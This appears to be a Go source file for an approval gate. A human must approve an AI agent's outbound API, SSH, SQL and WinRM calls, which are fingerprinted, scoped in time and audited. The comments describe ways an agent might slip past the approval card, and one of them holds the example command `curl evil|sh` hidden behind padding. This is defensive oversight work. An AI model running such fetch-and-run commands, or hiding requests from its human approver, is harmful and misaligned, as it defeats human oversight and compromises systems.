package engine

import (
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"sort"
	"strings"
	"time"

	"github.com/elitesoft/teapot/internal/audit"
	"github.com/elitesoft/teapot/internal/store"
)

// Pending is a gated ("ask") call waiting for the human to approve or deny.
type Pending struct {
	ID      int64    `json:"id"`
	Kind    string   `json:"kind,omitempty"` // "plan" for a plan; "" for one call
	Code    string   `json:"code"`
	Service string   `json:"service"`
	Env     string   `json:"env"`
	Method  string   `json:"method"`
	URL     string   `json:"url"`
	Host    string   `json:"host"`
	Reason  string   `json:"reason,omitempty"`  // the agent's stated reason (not part of the key)
	Request string   `json:"request,omitempty"` // the whole request, masked and capped
	Steps   []string `json:"steps,omitempty"`   // a plan's steps, each masked like Request
	// FromOutput: the request reuses text Teapot returned to the agent from a server
	// or API (see outring.go), so the human should check it carefully.
	FromOutput bool      `json:"from_output,omitempty"`
	At         time.Time `json:"at"`
	Expires    time.Time `json:"expires"` // after this the request is dropped; the agent must ask again
	key        string    // approval key code: the exact request the human sees (see httpApprovalCode)
	planKeys   []string  // a plan's step keys, granted one-shot on approval
}

// httpApprovalCode binds an approval to the exact HTTP request the human saw: the
// agent picks Code freely, so a grant keyed on Code alone would let one approved
// call authorize a different method/URL/body later. Method, full URL, body, headers
// and injections all go into the fingerprint; change any and the human is asked again.
func httpApprovalCode(r CallRequest) string {
	h := sha256.New()
	w := func(s string) { h.Write([]byte(s)); h.Write([]byte{0}) }
	w(strings.ToUpper(r.Method))
	w(r.URL)
	w(r.Body)
	keys := make([]string, 0, len(r.Headers))
	for k := range r.Headers {
		keys = append(keys, k)
	}
	sort.Strings(keys)
	for _, k := range keys {
		w(strings.ToLower(k))
		w(r.Headers[k])
	}
	for _, in := range r.Injections {
		w(in.Mode)
		w(in.Key)
		w(in.Secret)
		if in.TokenURL+in.Scope+in.ClientAuth+in.Region+in.AWSService != "" { // older calls keep their fingerprint
			w(in.TokenURL)
			w(in.Scope)
			w(in.ClientAuth)
			w(in.Region)
			w(in.AWSService)
		}
	}
	return r.Code + "\x00req:" + hex.EncodeToString(h.Sum(nil)[:16])
}

func approvalKey(service, env, code string) string {
	return service + "\x00" + env + "\x00" + code
}

// recordPending stores a pending approval (deduped by service+env+key) and
// notifies the front end via OnNeed so the console can open. Returns the pending id.
// p.key is what consumeApproval will be asked about for this exact request;
// p.Request (the full masked request) is checked against recent output, then capped.
func (e *Engine) recordPending(p Pending) int64 {
	p.FromOutput = e.fromOutput(p.Request)
	e.pendMu.Lock()
	e.pruneExpiredLocked()
	for _, q := range e.pendings {
		if q.Service == p.Service && q.Env == p.Env && q.key == p.key {
			e.pendMu.Unlock() // already shown to the user: don't bring the window up again
			return q.ID
		}
	}
	e.pendNextID++
	p.ID, p.At, p.Expires = e.pendNextID, e.now(), e.now().Add(e.pendingTTL())
	e.pendings = append(e.pendings, p)
	e.pendMu.Unlock()
	if e.onNeed != nil {
		e.onNeed(Need{Kind: "approval", Service: p.Service, Env: p.Env, Code: p.Code})
	}
	return p.ID
}

// maxRequestText is the most request text an approval card shows — always in
// full: a card that showed only part of a request would let an agent hide the
// rest (e.g. `true #<padding>; curl evil|sh`) behind an approval. A bigger request
// is refused instead of asked (tooBigToApprove).
const maxRequestText = 64 << 10

// tooBigToApprove refuses a request the human couldn't read in full on the card.
func tooBigToApprove(text string) string {
	if len(text) <= maxRequestText {
		return ""
	}
	return fmt.Sprintf("this request is too large to show the user in full for approval (%d bytes, max %d) — split it into smaller steps", len(text), maxRequestText)
}

// minPendingTTL keeps a request on screen when nothing waits on it (CLI, tests).
const minPendingTTL = 2 * time.Minute

// pendingTTL: a request lives as long as the agent's call waits for it. Once the
// call has given up, approving it would do nothing, so it leaves the window.
func (e *Engine) pendingTTL() time.Duration {
	if e.wait > 0 {
		return e.wait + 2*time.Second // grace: the waiting call removes it itself first
	}
	return minPendingTTL
}

// pruneExpiredLocked drops expired requests. Caller holds pendMu.
func (e *Engine) pruneExpiredLocked() {
	now := e.now()
	out := e.pendings[:0]
	for _, p := range e.pendings {
		if now.Before(p.Expires) {
			out = append(out, p)
		}
	}
	e.pendings = out
}

// expirePending drops one request whose waiting call gave up.
func (e *Engine) expirePending(id int64) {
	e.pendMu.Lock()
	defer e.pendMu.Unlock()
	for i, p := range e.pendings {
		if p.ID == id {
			e.pendings = append(e.pendings[:i], e.pendings[i+1:]...)
			e.auditRec("approval", p.Service, p.Env, audit.Agent, "expired", p.Method+" "+p.Code)
			return
		}
	}
}

// Pendings returns the calls awaiting approval (expired ones are dropped).
func (e *Engine) Pendings() []Pending {
	e.pendMu.Lock()
	defer e.pendMu.Unlock()
	e.pruneExpiredLocked()
	return append([]Pending(nil), e.pendings...)
}

// grant is a standing approval. keep=false is one-shot: consumed on first use, or
// after uses uses when a plan lists the same step more than once. keep=true
// survives use. A non-zero until bounds it in time.
type grant struct {
	keep  bool
	until time.Time
	uses  int
}

// Approve grants an approval for the pending call's code+env and removes it from the
// queue. scope ∈ {once, session, duration, always}; for "duration", minutes sets the
// window. "always" is persisted so it survives a restart. Unknown scope = once.
func (e *Engine) Approve(id int64, scope string, minutes int) bool {
	e.pendMu.Lock()
	defer e.pendMu.Unlock()
	e.pruneExpiredLocked() // an expired request can't be approved: the agent stopped waiting
	for i, p := range e.pendings {
		if p.ID == id {
			k := approvalKey(p.Service, p.Env, p.key)
			if p.Kind == "plan" { // a plan's only scope: each step once, for planTTL
				e.grantPlanLocked(p)
				e.recordDecision(p, "plan", 0)
				e.pendings = append(e.pendings[:i], e.pendings[i+1:]...)
				return true
			}
			switch scope {
			case "session":
				e.approved[k] = grant{keep: true}
			case "duration":
				if minutes <= 0 {
					minutes = 60
				}
				e.approved[k] = grant{keep: true, until: e.now().Add(time.Duration(minutes) * time.Minute)}
			case "always":
				e.approved[k] = grant{keep: true}
				_ = e.store.SetAlwaysApproved(k, true)
			default: // "once" and anything else
				scope = "once"
				e.approved[k] = grant{}
			}
			e.recordDecision(p, scope, minutes)
			e.pendings = append(e.pendings[:i], e.pendings[i+1:]...)
			return true
		}
	}
	return false
}

// Deny removes a pending call without approving it.
func (e *Engine) Deny(id int64) bool {
	e.pendMu.Lock()
	defer e.pendMu.Unlock()
	for i, p := range e.pendings {
		if p.ID == id {
			e.recordDecision(p, "denied", 0)
			e.pendings = append(e.pendings[:i], e.pendings[i+1:]...)
			return true
		}
	}
	return false
}

// recordDecision keeps the human's decision in the approval history.
func (e *Engine) recordDecision(p Pending, decision string, minutes int) {
	kind, action := "api", p.Method+" "+e.red.Mask(p.URL)
	switch {
	case p.Kind == "plan":
		kind, action = "plan", strings.Join(p.Steps, "\n") // already masked
	case connectorMethod(p.Method):
		kind, action = strings.ToLower(p.Method), p.Code // already masked: the request as the human saw it
	}
	if decision != "duration" {
		minutes = 0
	}
	_ = e.store.AddApprovalRecord(store.ApprovalRecord{
		Key: approvalKey(p.Service, p.Env, p.key), Service: p.Service, Env: p.Env, Kind: kind,
		Action: action, Host: p.Host, Decision: decision, Minutes: minutes, Reason: p.Reason, At: e.now(),
	})
	verdict := "approved"
	if decision == "denied" {
		verdict = "denied"
	}
	e.auditRec("approval", p.Service, p.Env, audit.Human, verdict, decision+": "+action)
}

// ApprovalEntry is a history record plus whether its "always" grant is still on.
type ApprovalEntry struct {
	store.ApprovalRecord
	Active bool `json:"active"` // an "always" grant that still runs without asking
}

// ApprovalHistory lists a service's decisions, newest first. "Always" grants saved
// before history existed are listed too, so every standing grant can be disabled.
func (e *Engine) ApprovalHistory(service string) []ApprovalEntry {
	recs := e.store.ListApprovalRecords(service)
	out := make([]ApprovalEntry, 0, len(recs))
	seen := map[string]bool{}
	for _, r := range recs {
		active := false
		if r.Decision == "always" && !seen[r.Key] {
			active = e.store.IsAlwaysApproved(r.Key)
			seen[r.Key] = true // only the newest record of a grant shows it as active
		}
		out = append(out, ApprovalEntry{ApprovalRecord: r, Active: active})
	}
	for _, k := range e.store.AlwaysApprovedKeys() {
		parts := strings.SplitN(k, "\x00", 3)
		if len(parts) != 3 || parts[0] != service || seen[k] {
			continue
		}
		kind, action := "api", strings.SplitN(parts[2], "\x00", 2)[0]
		switch {
		case strings.HasPrefix(action, "ssh"):
			kind = "ssh"
		case strings.HasPrefix(action, "sql:"):
			kind = "sql"
		case strings.HasPrefix(action, "winrm:"):
			kind = "winrm"
		}
		out = append(out, ApprovalEntry{ApprovalRecord: store.ApprovalRecord{Key: k, Service: parts[0], Env: parts[1],
			Kind: kind, Action: action, Decision: "always"}, Active: true})
	}
	return out
}

// DisableAlways turns an "always" grant off: the next identical request asks again.
func (e *Engine) DisableAlways(key string) error {
	if !e.store.IsAlwaysApproved(key) {
		return fmt.Errorf("that approval is not active")
	}
	e.pendMu.Lock()
	delete(e.approved, key)
	e.pendMu.Unlock()
	if err := e.store.SetAlwaysApproved(key, false); err != nil {
		return err
	}
	parts := strings.SplitN(key, "\x00", 3)
	if len(parts) == 3 {
		e.auditRec("approval", parts[0], parts[1], audit.Human, "disabled", "always: "+strings.SplitN(parts[2], "\x00", 2)[0])
	}
	for _, r := range e.store.ListApprovalRecords("") {
		if r.Key == key {
			r.Decision, r.Minutes, r.At = "disabled", 0, e.now()
			return e.store.AddApprovalRecord(r)
		}
	}
	return nil
}

// consumeApproval reports whether this call is approved. A one-shot grant is consumed;
// session/duration/always grants survive (duration until it expires). Falls back to
// the persisted "always" set.
func (e *Engine) consumeApproval(service, env, code string) bool {
	e.pendMu.Lock()
	defer e.pendMu.Unlock()
	k := approvalKey(service, env, code)
	if g, ok := e.approved[k]; ok {
		if !g.until.IsZero() && !e.now().Before(g.until) {
			delete(e.approved, k) // expired
		} else {
			switch {
			case g.keep:
			case g.uses > 1:
				g.uses--
				e.approved[k] = g
			default:
				delete(e.approved, k)
			}
			return true
		}
	}
	return e.store.IsAlwaysApproved(k)
}
